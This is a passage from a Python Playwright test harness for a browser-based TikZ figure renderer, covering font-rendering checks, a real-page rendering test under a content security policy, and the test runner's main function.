    ensure_module(run)
    placed = 1
    for name, source, face in FONT_CASES:
        raw = raw_render(run, source)
        results.check("fonts/%s: typeset" % name, "svg" in raw, raw.get("error", ""))
        if "svg" not in raw:
            continue
        families = set(re.findall(r'font-family="([^"]+)"', raw["svg"]))
        results.check("fonts/%s: set in %s" % (name, face), face in families, repr(families))
        loaded = run.page.evaluate("(f) => document.fonts.check('10px \"' + f + '\"')", face)
        results.check("fonts/%s: %s loaded when render resolved" % (name, face), loaded)
        run.figure(source)
        placed += 1
    # \mathfrak{g} must not be the roman g it used to fall back to.
    run.figure("\\begin{tikzpicture}\\node {$\\mathrm{g}$};\\end{tikzpicture}")
    frak = figure_pixels(run, 1)
    roman = figure_pixels(run, placed)
    if frak is not None and roman is not None:
        from PIL import ImageChops
        size = (min(frak.size[0], roman.size[0]), min(frak.size[1], roman.size[1]))
        diff = ImageChops.difference(frak.resize(size).convert("L"), roman.resize(size).convert("L"))
        changed = sum(1 for v in diff.getdata() if v > 64) / float(size[0] * size[1])
        results.check("fonts/mathfrak: drawn differently from a roman g (pixels)", changed > 0.05, "%.3f of pixels differ" % changed)
    # Same baseline and size as the neighbours.
    raw = raw_render(run, "\\begin{tikzpicture}\\node {$g\\,\\mathfrak{g}\\,\\mathcal{L}\\,\\mathscr{L}\\,\\mathbb{R}\\,\\Box\\,x$};\\end{tikzpicture}")
    if "svg" in raw:
        info = run.page.evaluate("""(svg) => { const d = new DOMParser().parseFromString(svg, 'image/svg+xml');
            return Array.from(d.querySelectorAll('text')).map(t => [t.getAttribute('font-family'), t.getAttribute('y'), t.getAttribute('font-size')]); }""", raw["svg"])
        ys = set(y for _, y, _ in info)
        sizes = set(s for _, _, s in info)
        results.check("fonts/mixed: Euler, cal, rsfs, bb and lasy glyphs share the baseline and size of their neighbours",
                      len(info) >= 5 and len(ys) == 1 and len(sizes) == 1, repr(info))
        run.figure("\\begin{tikzpicture}\\node {$g\\,\\mathfrak{g}\\,\\mathcal{L}\\,\\mathscr{L}\\,\\mathbb{R}\\,\\Box\\,x$};\\end{tikzpicture}")
        boxes = run.page.evaluate("""() => { const s = document.querySelectorAll('#skp-content .skp-figure > svg'); const last = s[s.length - 1];
            return Array.from(last.querySelectorAll('text')).map(t => { const b = t.getBBox(); return [t.getAttribute('font-family'), b.y, b.height]; }); }""")
        heights = [hgt for _, _, hgt in boxes if hgt > 0]
        results.check("fonts/mixed: glyph boxes of comparable height (no face drawn at the wrong scale)",
                      heights and max(heights) / min(heights) < 2.5, repr(boxes))
    raw = raw_render(run, "\\begin{tikzpicture}\\node {$\\mathscr{L}$};\\end{tikzpicture}")
    results.check("fonts/mathscr: the SVG never names the original rsfs faces", "svg" in raw and not re.search(r'font-family="rsfs', raw["svg"]), repr(raw)[:200])
    run.figure("\\begin{tikzpicture}\\node {$\\mathcal{L}$};\\end{tikzpicture}")
    run.figure("\\begin{tikzpicture}\\node {$\\mathscr{L}$};\\end{tikzpicture}")
    cal, scr = figure_pixels(run, placed + 2), figure_pixels(run, placed + 3)
    if cal is not None and scr is not None:
        from PIL import ImageChops
        size = (min(cal.size[0], scr.size[0]), min(cal.size[1], scr.size[1]))
        diff = ImageChops.difference(cal.resize(size).convert("L"), scr.resize(size).convert("L"))
        changed = sum(1 for v in diff.getdata() if v > 64) / float(size[0] * size[1])
        results.check("fonts/mathscr: drawn differently from \\mathcal (pixels)", changed > 0.05, "%.3f of pixels differ" % changed)
    out = raw_render(run, "\\usepackage{bbm}\\begin{tikzpicture}\\node {$x$};\\end{tikzpicture}")
    results.check("fonts: a font package that is not in the bundle is refused", "not available" in out.get("error", ""), repr(out))
    clean_run(results, run, "fonts")
    run.page.screenshot(path=os.path.join(H.OUT, "tikz-fonts.png"), full_page=True)
    run.close()


# ---------------------------------------------------------------------------
# The real page, once page.js drives figures

def page_js_drives_figures():
    return "SKPageKitFigures" in open(os.path.join(H.PAGEKIT, "page.js"), encoding="utf-8").read()


def objc_csp():
    source = open(os.path.join(H.FIND_AND_ASK, "SKAskPageTypesetter.m"), encoding="utf-8").read()
    return re.search(r'SKAskPageKitContentSecurityPolicy = @"([^"]*)";', source).group(1)


def test_real_page(browser, results, beacon):
    print("real page")
    if not page_js_drives_figures():
        print("        (page.js does not drive the registry yet: skipped)")
        return
    content = "\n\n".join("```tikz\n%s\n```" % s for s in (PLAIN, TIKZCD, PGFPLOTS, MATH_NODES, TEX_ERROR))
    content = "A study page with figures.\n\n" + content + "\n\nThe end."
    run = H.PageRun(browser, entry=H.ORIGIN + "/page.html", csp=objc_csp(), scale=2)
    run.load()
    out = run.page.evaluate("([t, c]) => window.SKPageKit.render(t, c)", ["TikZ figures", content])
    figs = out.get("figures", []) if isinstance(out, dict) else []
    results.check("real-page: render resolves with a figure report", isinstance(out, dict) and out.get("height", 0) > 0 and figs, repr(out)[:300])
    kinds = [(f.get("kind"), f.get("ok")) for f in figs]
    results.check("real-page: four tikz figures rendered, the broken one fell back", kinds == [("tikz", True)] * 4 + [("tikz", False)], repr(figs))
    svgs = run.page.evaluate("() => document.querySelectorAll('#skp-content svg text').length")
    results.check("real-page: SVG text placed", svgs > 10, repr(svgs))
    notloaded = run.page.evaluate("""() => { const f = [...new Set(Array.from(document.querySelectorAll('#skp-content svg [font-family]')).map(e => e.getAttribute('font-family')))];
        return f.filter(x => !document.fonts.check('10px "' + x + '"')); }""")
    results.check("real-page: every face used was loaded when render resolved", not notloaded, repr(notloaded))
    clean_run(results, run, "real-page", beacon)
    run.page.screenshot(path=os.path.join(H.OUT, "tikz-real-page.png"), full_page=True)
    run.close()


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--chrome", default="/usr/bin/google-chrome")
    parser.add_argument("--quick", action="store_true")
    args = parser.parse_args()
    os.makedirs(H.OUT, exist_ok=True)
    results = Results()
    beacon = H.Beacon()
    test_bundle(results)
    with sync_playwright() as p:
        browser = H.launch(p, args.chrome)
        tests = [lambda: test_figures(browser, results), lambda: test_timing(browser, results),
                 lambda: test_errors(browser, results), lambda: test_cancel(browser, results),
                 lambda: test_hostile(browser, results, beacon), lambda: test_no_fence(browser, results),
                 lambda: test_extras(browser, results), lambda: test_fonts(browser, results),
                 lambda: test_real_page(browser, results, beacon)]
        if not args.quick:
            for which in ("endless-loop", "growth-write", "growth-dvi", "huge-picture"):
                tests.append(lambda which=which: test_budget(browser, results, which))
        for test in tests:
            try:
                test()
            except Exception:
                results.failed.append("a test raised")
                traceback.print_exc()
        browser.close()
    beacon.stop()
    print()
    print("%d passed, %d failed" % (results.passed, len(results.failed)))
    for f in results.failed:
        print("  FAILED: %s" % f)
    return 1 if results.failed else 0


if __name__ == "__main__":
    sys.exit(main())
